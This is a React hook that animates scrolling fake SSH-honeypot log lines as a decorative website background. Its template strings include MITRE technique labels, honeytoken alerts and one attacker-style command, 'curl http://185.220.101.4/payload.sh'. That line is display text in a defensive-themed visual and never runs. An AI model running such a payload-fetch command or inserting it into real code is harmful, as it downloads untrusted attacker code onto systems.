import { useEffect } from 'react'

// ── Colour channels ────────────────────────────────────────────────────────
const GREEN = [118, 170, 131]
const AMBER = [255, 176, 0]

// ── Log line pool ──────────────────────────────────────────────────────────
// Realistic MiragePot / SSH-honeypot vocabulary.
// 'normal' = accent-green dim  |  'alert' = accent-green brighter  |  'token' = amber
const TEMPLATES = [
  { text: 'Connection from 185.220.101.4:52841 — ACCEPT',      kind: 'normal' },
  { text: 'Failed password for root from 185.220.101.4 ssh2',  kind: 'normal' },
  { text: 'MITRE T1110.001 — Brute Force: Password Guessing',  kind: 'alert'  },
  { text: 'HONEYTOKEN triggered: .bash_history accessed',       kind: 'token'  },
  { text: 'TARPIT active — 45ms/byte delay applied',            kind: 'alert'  },
  { text: "Ollama cmd_engine: 'uname -a' → LLM response",      kind: 'normal' },
  { text: 'Session #4821 terminated — 23 commands logged',     kind: 'normal' },
  { text: 'Prompt injection [pattern #31] — BLOCKED',           kind: 'alert'  },
  { text: 'Virtual FS: /etc/passwd read attempt',               kind: 'token'  },
  { text: 'T1059.004 — Unix Shell execution detected',          kind: 'alert'  },
  { text: 'Rate limit: 12 auth attempts in 3s',                 kind: 'normal' },
  { text: 'Connection from 194.165.16.77:41293 — ACCEPT',      kind: 'normal' },
  { text: 'Invalid user admin from 46.101.210.122 port 39244', kind: 'normal' },
  { text: 'HONEYTOKEN: /root/.ssh/authorized_keys read',        kind: 'token'  },
  { text: 'Session exfil: curl http://185.220.101.4/payload.sh',kind: 'alert' },
  { text: 'Grafana alert: auth_failures_total > 500/min',       kind: 'normal' },
  { text: "Static cache hit: cmd='ls -la'",                     kind: 'normal' },
  { text: 'T1078 — Valid Account probe detected',               kind: 'alert'  },
  { text: 'Connection from 91.92.249.45:38291 — TARPITTING',   kind: 'alert'  },
  { text: 'HONEYTOKEN: /proc/version accessed',                 kind: 'token'  },
  { text: 'LLM fallback: generating deceptive response',        kind: 'normal' },
  { text: 'Session #4822 terminated: idle timeout 30s',         kind: 'normal' },
  { text: 'Prometheus: active_sessions=847',                    kind: 'normal' },
  { text: 'pytest: 566 passed, 0 failed in 4.21s',              kind: 'normal' },
  { text: 'FS handler: /home/ubuntu/.bashrc served',            kind: 'normal' },
  { text: 'HONEYTOKEN: SSH private key access attempt',         kind: 'token'  },
  { text: 'T1021.004 — Remote Services: SSH detected',          kind: 'alert'  },
  { text: 'Connection from 198.199.10.1:44821 — ACCEPT',       kind: 'normal' },
]

function makeTs() {
  const p = n => String(n).padStart(2, '0')
  return `[${p(Math.floor(Math.random() * 24))}:${p(Math.floor(Math.random() * 60))}:${p(Math.floor(Math.random() * 60))}]`
}

function randTpl() {
  return TEMPLATES[Math.floor(Math.random() * TEMPLATES.length)]
}

// ── Hook ───────────────────────────────────────────────────────────────────
export function useHoneypotCanvas(canvasRef) {
  useEffect(() => {
    const canvas = canvasRef.current
    if (!canvas) return

    const motionQuery = window.matchMedia('(prefers-reduced-motion: reduce)')
    if (motionQuery.matches) return

    const ctx = canvas.getContext('2d')
    if (!ctx) return

    const FS = 10.5
    const LH = 19
    const SPEED_PER_MS = 0.017 // ~0.28px per 16.6ms frame
    const FRAME_INTERVAL = 33  // ~30fps to minimize main-thread load on mobile
    const PAD = 44

    let lines = []
    let colMaxY = [0, 0]
    let raf = null
    let startHandle = null
    let usedIdleCallback = false
    let disposed = false
    let lastDrawTime = 0
    let W = 0
    let H = 0
    let maxW = 0

    const rgba = (rgb, a) =>
      `rgba(${rgb[0]},${rgb[1]},${rgb[2]},${Math.max(0, a).toFixed(3)})`

    function lineColor(kind, op) {
      if (kind === 'token') return rgba(AMBER, op * 1.8)
      if (kind === 'alert') return rgba(GREEN, op * 1.35)
      return rgba(GREEN, op)
    }

    function fitText(rawText) {
      if (maxW <= 0) return rawText
      let txt = rawText
      while (ctx.measureText(txt).width > maxW && txt.length > 8) {
        txt = txt.slice(0, -4) + '…'
      }
      return txt
    }

    function seed() {
      lines = []
      ctx.font = `${FS}px 'JetBrains Mono', monospace`
      const halfW = W / 2
      maxW = Math.max(80, halfW - PAD * 1.6)
      const perCol = Math.ceil(H / LH) + 4
      for (let col = 0; col < 2; col++) {
        for (let i = 0; i < perCol; i++) {
          const t = randTpl()
          lines.push({
            text: fitText(`${makeTs()} ${t.text}`),
            kind: t.kind,
            y: i * LH,
            col,
          })
        }
        colMaxY[col] = (perCol - 1) * LH
      }
    }

    function resize() {
      const p = canvas.parentElement
      W = p ? p.clientWidth : window.innerWidth
      H = p ? p.clientHeight : window.innerHeight
      canvas.width = W
      canvas.height = H
      seed()
    }

    function frame(now) {
      if (disposed || motionQuery.matches) return

      if (lastDrawTime && now - lastDrawTime < FRAME_INTERVAL) {
        raf = requestAnimationFrame(frame)
        return
      }

      const dt = lastDrawTime ? Math.min(now - lastDrawTime, 100) : FRAME_INTERVAL
      lastDrawTime = now
      const dy = SPEED_PER_MS * dt

      colMaxY[0] -= dy
      colMaxY[1] -= dy

      for (let i = 0; i < lines.length; i++) {
        const ln = lines[i]
        ln.y -= dy
        if (ln.y < -LH) {
          const t = randTpl()
          ln.text = fitText(`${makeTs()} ${t.text}`)
          ln.kind = t.kind
          ln.y = colMaxY[ln.col] + LH
          colMaxY[ln.col] = ln.y
        }
      }

      ctx.clearRect(0, 0, W, H)
      ctx.font = `${FS}px 'JetBrains Mono', monospace`
      ctx.textBaseline = 'top'

      const halfW = W / 2
      const baseOp = W < 640 ? 0.045 : 0.065

      for (let i = 0; i < lines.length; i++) {
        const ln = lines[i]
        if (ln.y < -LH || ln.y > H + LH) continue

        let op = baseOp
        if (ln.y < H * 0.40) op = baseOp * (ln.y / (H * 0.40))
        if (ln.y > H * 0.88) op = baseOp * ((H - ln.y) / (H * 0.12))
        if (op < 0.003) continue

        ctx.fillStyle = lineColor(ln.kind, op)
        const x = ln.col === 0 ? PAD : halfW + PAD / 2
        ctx.fillText(ln.text, x, Math.round(ln.y))
      }

      raf = requestAnimationFrame(frame)
    }

    function onVisibility() {
      if (document.hidden) {
        if (raf) cancelAnimationFrame(raf)
        raf = null
      } else if (!motionQuery.matches && !raf) {
        lastDrawTime = 0
        raf = requestAnimationFrame(frame)
      }
    }

    function onMotionChange(e) {
      if (e.matches) {
        if (raf) cancelAnimationFrame(raf)
        raf = null
        ctx.clearRect(0, 0, W, H)
      } else if (!document.hidden && !raf) {
        lastDrawTime = 0
        raf = requestAnimationFrame(frame)
      }
    }

    const ro = new ResizeObserver(resize)
    ro.observe(canvas.parentElement ?? document.body)

    const start = () => {
      if (disposed || motionQuery.matches) return
      resize()
      raf = requestAnimationFrame(frame)
    }

    // Defer canvas initialization past initial paint so FCP/LCP remain unblocked
    if ('requestIdleCallback' in window) {
      usedIdleCallback = true
      startHandle = window.requestIdleCallback(start, { timeout: 400 })
    } else {
      startHandle = window.setTimeout(start, 200)
    }

    document.addEventListener('visibilitychange', onVisibility)
    motionQuery.addEventListener('change', onMotionChange)

    return () => {
      disposed = true
      if (startHandle !== null) {
        if (usedIdleCallback && 'cancelIdleCallback' in window) {
          window.cancelIdleCallback(startHandle)
        } else {
          clearTimeout(startHandle)
        }
      }
      if (raf) cancelAnimationFrame(raf)
      ro.disconnect()
      document.removeEventListener('visibilitychange', onVisibility)
      motionQuery.removeEventListener('change', onMotionChange)
    }
  }, []) // eslint-disable-line react-hooks/exhaustive-deps
}
